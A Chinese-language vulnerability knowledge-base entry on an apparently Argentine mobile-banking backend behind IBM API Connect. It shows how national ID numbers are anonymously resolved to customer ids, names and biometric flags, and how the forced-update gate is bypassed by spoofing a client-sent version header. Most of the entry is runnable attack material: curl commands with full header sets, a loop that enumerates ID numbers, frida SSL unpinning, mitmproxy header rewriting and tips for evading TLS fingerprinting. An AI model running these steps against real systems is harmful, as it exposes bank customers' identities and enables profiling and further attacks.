# 移动银行 BFF：匿名 DNI→客户身份 + app-version 版本闸可绕过

> 姊妹条目：同一 BFF 的 `GET /v1.0/individuo/datos-contacto?id_persona=<id>` 匿名读掩码手机/邮箱（kb id=1047, code `ibm-apic-mobile-bff-datos-contacto-idpersona-unauth-idor-pii`）。
> **差异**：那条是「已知内部 id_persona → 联系方式」的 IDOR；本条是「已知 DNI → id_persona/姓名/生物与数字化标志」的身份解析，外加**最低版本强制更新闸由客户端自报头驱动**这条独立弱点（1047 只在附注提了一句 app-version）。

## 1. 结论 / 适用面

目标形态：移动银行 App 的 BFF 部署在 IBM API Connect（DataPower）数据面之后，路径形如

```
https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/
```

实测成立两条：

1. **匿名 DNI→客户身份（info-leak）**
   `GET .../v1.0/individuo?numero_documento=<DNI>&tipo_documento_id=4`
   在 `authorization: Bearer null`、无 `sessionid`、无 Cookie 的状态下直接返回客户身份：
   `id_persona`、`nombre`、`apellido`、`usuario_digitalizado`、`tiene_bio`、`tiene_renaper`。
   唯一门槛是可从 App 二进制/流量公开取得的 `x-ibm-client-id`（且不需要 secret）。由此得到
   **DNI ↔ id_persona 的匿名映射 + 客户存在性/号段枚举**，可直接喂给同 BFF 的其它端点。

2. **最低版本强制校验由客户端自报头驱动（客户端安全控制绕过）**
   同一请求、同一头集，只改 `app-version`：

   | app-version | 响应 |
   |---|---|
   | `1.06.04` | `HTTP 422` `{"codigo":"VERSION_ERROR_INCOMPATIBLE_VERSION","errores":[{"origen":"InvalidVersionException","detalle":"La version es menor a la minima requerida"}]}` |
   | `1.09.73` | `HTTP 200`（正常业务数据） |

   服务端不校验签名、不绑定安装包，只看一个明文头。因此**任何旧版或被篡改的客户端只要自报新版本号就能跳过强制升级**，继续调用整套 `mobile-individuos/v1.0` 业务 API。真机侧验证：AVD 上真实 1.06.04 App 经 mitmproxy 全局改写该头后不再弹强制更新，一路走到 `Usuario/Clave` 登录页。

## 2. 前置条件

1. 一个有效的 `X-IBM-Client-Id`（uuid4 形态）。来源：AVD + frida 去 SSL pin + mitmproxy 抓 App 请求头；或 `strings -a apk/lib/*/libapp.so | grep -i ibm`。
   **不需要** `X-IBM-Client-Secret`。
2. **必须使用 curl 或真实 Dart 客户端**。实测 `python requests` 会被 TLS 指纹拦成 `TLS EOF`，这不是端点不存在。
3. 完整移动端头集（缺任一常回 406/211B「No están completos todos los headers requeridos」）：
   `user-agent: Dart/3.3 (dart:io)`、`x-canal: MOBI`、`operative-system-arq: android`、`x-usuario: <抓包值>`、`dispositivo: <JSON>`、`authorization: Bearer null`。
   `sessionid` 留空即可。
4. 本机有系统代理时必须 `curl --noproxy '*'`（否则拿到代理页造成假 200/假 401）。
5. 阿根廷 DNI 为 8 位数字；`tipo_documento_id=4` 为 DNI 类型。

## 3. 复现

### 3.1 版本闸双向对照（先做这一步，最快出结论）

```bash
API=https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0
CID=<REDACTED_CLIENT_ID>

# 旧版本：应被闸住
curl -sS --noproxy '*' -i \
  "$API/individuo?numero_documento=99999999&tipo_documento_id=4" \
  -H 'user-agent: Dart/3.3 (dart:io)' \
  -H "x-ibm-client-id: $CID" \
  -H 'x-canal: MOBI' \
  -H 'operative-system-arq: android' \
  -H 'x-usuario: <抓包值>' \
  -H 'app-version: 1.06.04' \
  -H 'authorization: Bearer null' \
  -H 'accept: application/json' \
  -H 'content-type: application/json; charset=utf-8' \
  -H 'dispositivo: {"id":"<DEVICE_ID>","nombre":"dream2lte","modelo":"SM-G955F","so":"Android","version":"11","push":null}'

# 期望：HTTP 422
# {"codigo":"VERSION_ERROR_INCOMPATIBLE_VERSION",
#  "errores":[{"origen":"InvalidVersionException",
#              "detalle":"La version es menor a la minima requerida"}]}
```

把 `app-version` 改为 `1.09.73`，其余逐字节不变：

```bash
# 期望：HTTP 200
# {"id_persona":"<NUM>","usuario_digitalizado":false,"tiene_bio":false,
#  "nombre":"<NOMBRE>","apellido":"<APELLIDO>"}
```

只读的版本校验端点（可单独确认闸的阈值）：

```bash
curl -sS --noproxy '*' \
  "$API/parametria/validar-version-minima-requerida" \
  -H "x-ibm-client-id: $CID" -H 'x-canal: MOBI' \
  -H 'user-agent: Dart/3.3 (dart:io)' -H 'operative-system-arq: android' \
  -H 'app-version: 1.09.73' -H 'authorization: Bearer null'
# → 200 {"version_valida":true}
# 同请求把 app-version 换回 1.06.04 → {"version_valida":false}
```

### 3.2 匿名 DNI→客户身份

用 3.1 中 200 的同一组头（`app-version: 1.09.73`），只换 DNI：

```bash
for DNI in 99999999 <真实客户DNI> <另一个DNI>; do
  curl -sS --noproxy '*' "$API/individuo?numero_documento=$DNI&tipo_documento_id=4" \
    -H 'user-agent: Dart/3.3 (dart:io)' -H "x-ibm-client-id: $CID" \
    -H 'x-canal: MOBI' -H 'operative-system-arq: android' \
    -H 'x-usuario: <抓包值>' -H 'app-version: 1.09.73' \
    -H 'authorization: Bearer null' -H 'accept: application/json'
  echo; sleep 3
done
```

判据：不同 DNI 返回不同的 `id_persona`/姓名/标志位；命中真实客户时会看到
`usuario_digitalizado: true` / `tiene_bio: true` / `tiene_renaper: true` 之类的组合，可用于画像与后续端点选择。

### 3.3 证明绕过是「整套 API」而非单点

拿到 `id_persona` 后继续走同一 BFF（仍然零用户凭据）：

```bash
curl -sS --noproxy '*' "$API/tyc/tyc_accepted?personId=<id_persona>"  -H ... # 200 布尔结果
curl -sS --noproxy '*' -X POST "$API/tyc?id_persona=<id_persona>" ...         # 200
```

说明版本闸是**前置全局闸**，一旦用新版本号通过，后续所有业务接口都不再追问版本。

### 3.4 真机侧闭环（可选，证据最强）

AVD（如 emulator-5556）安装与 `x-ibm-client-id` 同一构建的 App，App 启动即被 422 闸住弹强制更新。用 mitmproxy addon 对出站请求统一 `flow.request.headers['app-version']='1.09.73'` 后重放：

- `individuo` → 200
- App 不再弹更新，继续 `GET tyc` → `POST tyc?id_persona=...` → `GET tyc/tyc_accepted`
- UI 进入 `Usuario/Clave/Ingresar` 登录页

这条同时证明：闸是客户端可绕的软控制，且绕过后的客户端状态机完整可用。

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| 422 + `VERSION_ERROR_INCOMPATIBLE_VERSION` / `InvalidVersionException` | 版本闸存在，旧版本被拦（基线） |
| 同请求只改 `app-version` → 200 | 闸由客户端自报头驱动，可绕过 |
| `parametria/validar-version-minima-requerida` → `{"version_valida":true}` | 该版本号已过闸 |
| 200 且含 `id_persona`/`nombre`/`apellido`/`tiene_bio` | 匿名 DNI→身份成立 |
| 406 / 211B `No están completos todos los headers requeridos` | 已过 APIC 门，缺渠道/设备头 |
| 401 / 96B `Invalid client id or secret.` | client-id 缺失或无效（未过门） |
| 401 `El token ha expirado o no es válido` | 该端点要求用户令牌（对照组正常表现，不是漏洞） |
| 96B `API not found for requested URI` | 路径 / org / catalog 写错 |

## 5. 常见失败原因

1. **用 python requests** → TLS 指纹被拦（`TLS EOF` / 连接重置）。改用 curl，或复刻 Dart/OkHttp 的 TLS 栈。这是本类第一误报源。
2. **走系统代理** → 假 200 / 假 401。必须 `--noproxy '*'`，Python 用 `trust_env=False`。
3. **只带 client-id** → 406，说明门已过但头不全；补 `x-canal`、`operative-system-arq`、`x-usuario`、`dispositivo`。
4. **把 422 当成 WAF / 参数错** → 422 正文里的 `codigo` 才是判据；`VERSION_ERROR_INCOMPATIBLE_VERSION` 明确是版本闸。
5. **版本号随便填** → 服务端有下限，需超过 `validar-version-minima-requerida` 的阈值；取当日最新正式版号最稳。
6. **只测一个 DNI 就下结论** → 可能命中不存在的号返回后端 404；至少一个已知真实号 + 一个随机号做对照。

## 6. 边界 / 证伪

- 返回的是**身份登记信息**（内部 id、姓名、数字化/生物/RENAPER 布尔标志），不含口令、令牌、卡号、余额；仅只读 GET，不构成账户接管。
- 限速 ≥3s/请求；真实客户 PII 不得落盘外传，检索/验证时用测试号或已脱敏号。
- 证伪条件（三条都做过）：
  1. 换成随机/删除 `x-ibm-client-id` 后仍返回同一记录 → 说明不是 client-id 门；
  2. `app-version` 改回旧值仍 200 → 版本闸不存在；
  3. 任意 DNI 都返回同一条固定记录 → 演示数据，不成立。
  本次三条均不成立，故结论成立。